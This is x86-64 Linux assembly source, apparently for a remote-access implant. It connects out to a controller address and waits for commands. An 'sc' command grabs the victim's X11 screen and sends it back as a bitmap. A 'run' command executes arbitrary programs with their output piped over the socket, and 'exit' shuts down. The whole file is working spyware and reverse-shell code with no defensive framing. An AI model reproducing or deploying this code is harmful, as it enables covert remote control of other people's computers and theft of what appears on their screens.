.intel_syntax noprefix
.include "include/sender.inc"
.global sender
.text
sender:
.socket:
    mov rax,41
    mov rdi,2
    mov rsi,1
    mov rdx,0
    syscall
    test rax,rax
    js .s_err
    mov [listener],eax
.connect:
    mov rax,42
    mov edi,[listener]
    lea rsi,[sockaddr_struc]
    mov rdx,16
    syscall
    test rax,rax
    js .error

.read_from_listener:
    mov rax,0
    mov edi,[listener]
    lea rsi,[input_buf]
    mov rdx,127
    syscall
    test rax,rax
    jle .error
    mov byte ptr [input_buf + rax], 0
.exit_cmd:
    mov eax,dword ptr [input_buf]
    cmp eax,dword ptr [exit_cmd_msg]
    je .ex_cmd
.sc_cmd:
    mov ax,word ptr [input_buf]
    cmp ax,word ptr [sc]
    jne .cmd_run
    mov rax,21
    lea rdi,[x11_addr + 2] # i use x11_addr + 2 to get the string of x11-unix/x0
    mov rsi,0
    syscall
    test rax,rax
    js .file_dosent_exist
    mov rax,41
    mov rdi,1
    mov rsi,1
    mov rdx,0
    syscall
    mov [file_fd],rax
    mov rax,42
    mov rdi,[file_fd]
    lea rsi,[x11_addr]
    mov rdx,110
    syscall
    test rax,rax
    jne .error

    mov rax,1
    mov rdi,[file_fd]
    lea rsi,[x11_handshake]
    mov rdx,12
    syscall
    cmp rax,12
    jne .error
    mov rax,0
    mov rdi,[file_fd]
    lea rsi,[bytes_8_buf]
    mov rdx,8
    syscall
    cmp byte ptr [bytes_8_buf],1
    jb .error
    ja .auth_err
    mov r13,0

.read:
    movzx rdx,word ptr [bytes_8_buf + 6]
    shl rdx,2
    mov r12,rdx
    mov rax,0
    mov rdi,[file_fd]
    lea rsi,[x11_buf + r13]
    syscall
    test rax,rax
    jle .peer_closed
    add r13,rax
    sub rdx,r13
    cmp r13,r12
    jb .read

.root_id:
    movzx eax,word ptr [x11_buf + 24 -8]
    lea rsi,[x11_buf + 40]
    add eax,3
    and eax,~3
    add eax,40 -8

    movzx ebx,byte ptr [x11_buf + 29 -8]
    shl ebx,3
    add eax,ebx
    mov r8d,dword ptr [x11_buf + rax] # r8d holds the root id
    mov [root_id],r8d
.width_height:
    mov r14w,word ptr [x11_buf + rax + 20]
    mov r15w, word ptr [x11_buf + rax + 22]
.bmp_header:
    mov ecx,54
    lea rsi,[bmp_header]
    lea rdi,[bmp_buf]
    rep movsb
    movzx r8d,r14w
    movzx r9d,r15w
    mov eax,r8d
    imul eax,r9d
    shl eax,2
    mov dword ptr [bmp_buf + 34],eax
    add eax,54
    mov dword ptr [bmp_buf + 2],eax
    mov dword ptr [bmp_buf + 18],r8d
    mov dword ptr [bmp_buf + 22],r9d
.getimage:
    mov byte ptr [getimg_req],73
    mov byte ptr [getimg_req + 1],2
    mov word ptr [getimg_req + 2],5

    # uses [root_id] from eariler
    mov eax,dword ptr [root_id]
    mov dword ptr [getimg_req + 4],eax
    # x-y, width-height
    mov word ptr [getimg_req + 8],0
    mov word ptr [getimg_req + 10],0
    mov word ptr [getimg_req + 12],r14w
    mov word ptr [getimg_req + 14],r15w
    mov dword ptr [getimg_req + 16],0xffffffff
.send_getimage:
    mov rax,1
    mov rdi,[file_fd]
    lea rsi,[getimg_req]
    mov rdx,20
    syscall

    lea r13,[reply_hdr]
    mov rbx,0
.idk_loop_name:
    mov rax,0
    mov rdi,[file_fd]
    mov rsi,r13
    mov rdx,32
    sub rdx,rbx
    syscall
    cmp rax,-4
    je .idk_loop_name
    test rax,rax
    jle .error
    add r13,rax
    add rbx,rax
    cmp rbx,32
    jb .idk_loop_name
.read_getimage:
    cmp byte ptr [reply_hdr],1
    jne .getimage_err
    mov eax,[reply_hdr + 4]
    shl eax,2
    test rax,rax
    jz .pixels_done
    mov r12,rax
    mov r14,rax # total pixel byte count for .bmp inside r14
    mov rax,9
    mov rdi,0
    mov rsi,r12
    mov rdx,3
    mov r10,0x22
    mov r8,-1
    mov r9,0
    syscall
    cmp rax, -4096
    ja .error
    mov [buf_ptr],rax
    mov r13,rax
.read_loop:
    test r12,r12
    jz .pixels_done
    mov rax,0
    mov rdi,[file_fd]
    mov rsi,r13
    mov rdx,r12
    syscall

    cmp rax,-4
    je .read_loop
    test rax,rax
    jle .error
    add r13,rax
    sub r12,rax
    jmp .read_loop
.pixels_done:
.done_write:
    mov rax,3
    mov rdi,[file_fd]
    syscall
    mov r15,r14
    add r15,54
    mov [bmp_total_len],r15

    lea rsi,[bmp_total_len]
    mov rdx,8
    call .send_bmp
    lea rsi,[bmp_buf]
    mov rdx,54
    call .send_bmp

    movzx r8,word ptr [bmp_buf + 18]
    shl r8,2
    movzx r9,word ptr [bmp_buf + 22]
    mov rbx,[buf_ptr]
    add rbx,r14
    sub rbx,r8
.send_bmp_rev:
    test r9,r9
    jz .after_bmp
    dec r9
    mov rsi,rbx
    mov rdx,r8
    call .send_bmp
    sub rbx,r8
    jmp .send_bmp_rev
.after_bmp:
    mov rax,1
    mov edi,[listener]
    lea rsi,[bmp_ok]
    mov rdx,bmp_ok_len
    syscall
    jmp .read_from_listener
.send_bmp:
.bmp_loop:
    test rdx,rdx
    jz .bmp_done
    mov r10,rdx
    cmp r10,128
    jbe .bmp_ddd
    mov r10,128
.bmp_ddd:
    push rdx
    mov rdx,r10
    mov rax,1
    mov edi,[listener]
    syscall
    pop rdx
    
    cmp rax,-4
    je .bmp_loop
    test rax,rax
    jle .error

    add rsi,rax
    sub rdx,rax
    jmp .bmp_loop
.bmp_done:
    ret
# finish of "sc_cmd"

# start of "cmd_run"
.cmd_run:
    mov eax,dword ptr [input_buf]
    and eax,0x00FFFFFF
    cmp eax,0x006e7572 # checking for 'run'
    jne .cmd_not_found 
    # je .no_args # fix this so if run runs alone it will branche to this
    lea r8,[input_buf + 4]
    mov rdi,r8
    mov al,10
    mov rcx,124
    repne scasb
    mov byte ptr [rdi -1],0

    mov rax,57
    syscall
    test rax,rax
    js .error
    jz .middle_child
    mov rdi,rax
    xor rsi,rsi
    xor rdx,rdx
    xor r10,r10
    mov rax,61
    syscall
    jmp .read_from_listener
.middle_child:
    mov rax,57
    syscall
    test rax,rax
    js .mid_exit
    jz .child_exec
.mid_exit:
    mov rax,60
    xor rdi,rdi
    syscall
.child_exec:
    mov rax,33
    mov edi,[listener]
    mov rsi,1
    syscall

    mov rax,33
    mov edi,[listener]
    mov rsi,2
    syscall
    mov rax,3
    mov edi,[listener]
    syscall
    lea rdi,[cmd_path]
    mov rsi,r8
    cmp byte ptr [r8],'/'
    je .copy_cmd
    lea r12,[pathes]
    mov rcx,3
.try:
    push rcx
    push r8
    lea rdi,[cmd_path]
    mov rsi,r12
.copy_path:
    mov al, byte ptr [rsi]
    mov byte ptr [rdi],al
    inc rsi
    inc rdi
    test al,al
    jnz .copy_path
    dec rdi
    pop rsi
    push rsi
.copy_cmd:
    mov al,byte ptr [rsi]
    mov byte ptr [rdi],al
    inc rsi
    inc rdi
    test al,al
    jnz .copy_cmd

    mov rax,21
    lea rdi,[cmd_path]
    mov rsi,1
    syscall
    pop r8
    pop rcx
    test rax,rax
    jz .found
.advance:
    inc r12
    cmp byte ptr [r12 - 1],0
    jne .advance
    dec rcx
    jnz .try
    jmp .child_fail
.found:
    lea r8,[cmd_path]
    lea r9,[run_argv]
    mov [r9],r8
    mov [r9 + 8],r11
    mov qword ptr [r9 + 8],0

    lea rax,[env_display]
    mov qword ptr [run_envp],rax
    lea rax,[env_path]
    mov qword ptr [run_envp + 8],rax
    mov qword ptr [run_envp + 16],0

    mov rax,59
    mov rdi,r8
    mov rsi,r9
    lea rdx,[run_envp]
    syscall
# finish of "run_cmd" if syscall 59 fails it will go into 
# "child_fail" and exit and then wait4 wakes the parent process
.child_fail:
    mov rax,1
    mov edi,[listener]
    lea rsi,[command_not_found_path]
    mov rdx,command_not_found_len
    syscall
    mov rax,60
    mov rdi,1
    syscall
.file_dosent_exist:
    mov rax,1
    mov edi,[listener]
    lea rsi,x11_file_not_found
    mov rdx,x11_file_not_len
    syscall
    jmp .read_from_listener
.getimage_err:
    mov rax,1
    mov edi,[listener]
    lea rsi,[getimage_err]
    mov rdx,getimage_err_len
    syscall
    movzx eax,byte ptr [reply_hdr + 1]
    add al,'0'
    mov byte ptr [reply_hdr + 1],al
    mov byte ptr [reply_hdr + 2],10
    mov rax,1
    mov edi,[listener]
    lea rsi,byte ptr [reply_hdr + 1]
    mov rdx,2
    syscall
    jmp .read_from_listener
.peer_closed:
    mov rax,1
    mov edi,[listener]
    lea rsi,[peer]
    mov rdx,peer_len
    syscall
    jmp .read_from_listener
.error:
    mov rax,1
    mov edi,[listener]
    lea rsi,[unk_err]
    mov rdx,unk_len
    syscall
    jmp .read_from_listener
.auth_err:
    mov rax,1
    mov edi,[listener]
    lea rsi,[x11_auth_err]
    mov rdx,x11_auth_len
    syscall
    jmp .read_from_listener
.cmd_not_found:
    cmp byte ptr [input_buf],0
    je .read_from_listener
    mov rax,1
    mov edi,[listener]
    lea rsi,[cmd_not_found_msg]
    mov rdx,cmd_not_found_len
    syscall
    jmp .read_from_listener
.ex_cmd:
    mov rax,48
    mov edi,[listener]
    mov rsi,2
    syscall
    mov rax,3
    mov rdi,[listener]
    syscall
    mov rax,60
    mov rdi,0
    syscall
.s_err:
    mov rax,1
    mov edi,[listener]
    lea rsi,[sock_err_msg]
    mov rdx,sock_err_len
    syscall
    mov rax,60
    mov rdi,1
    syscall
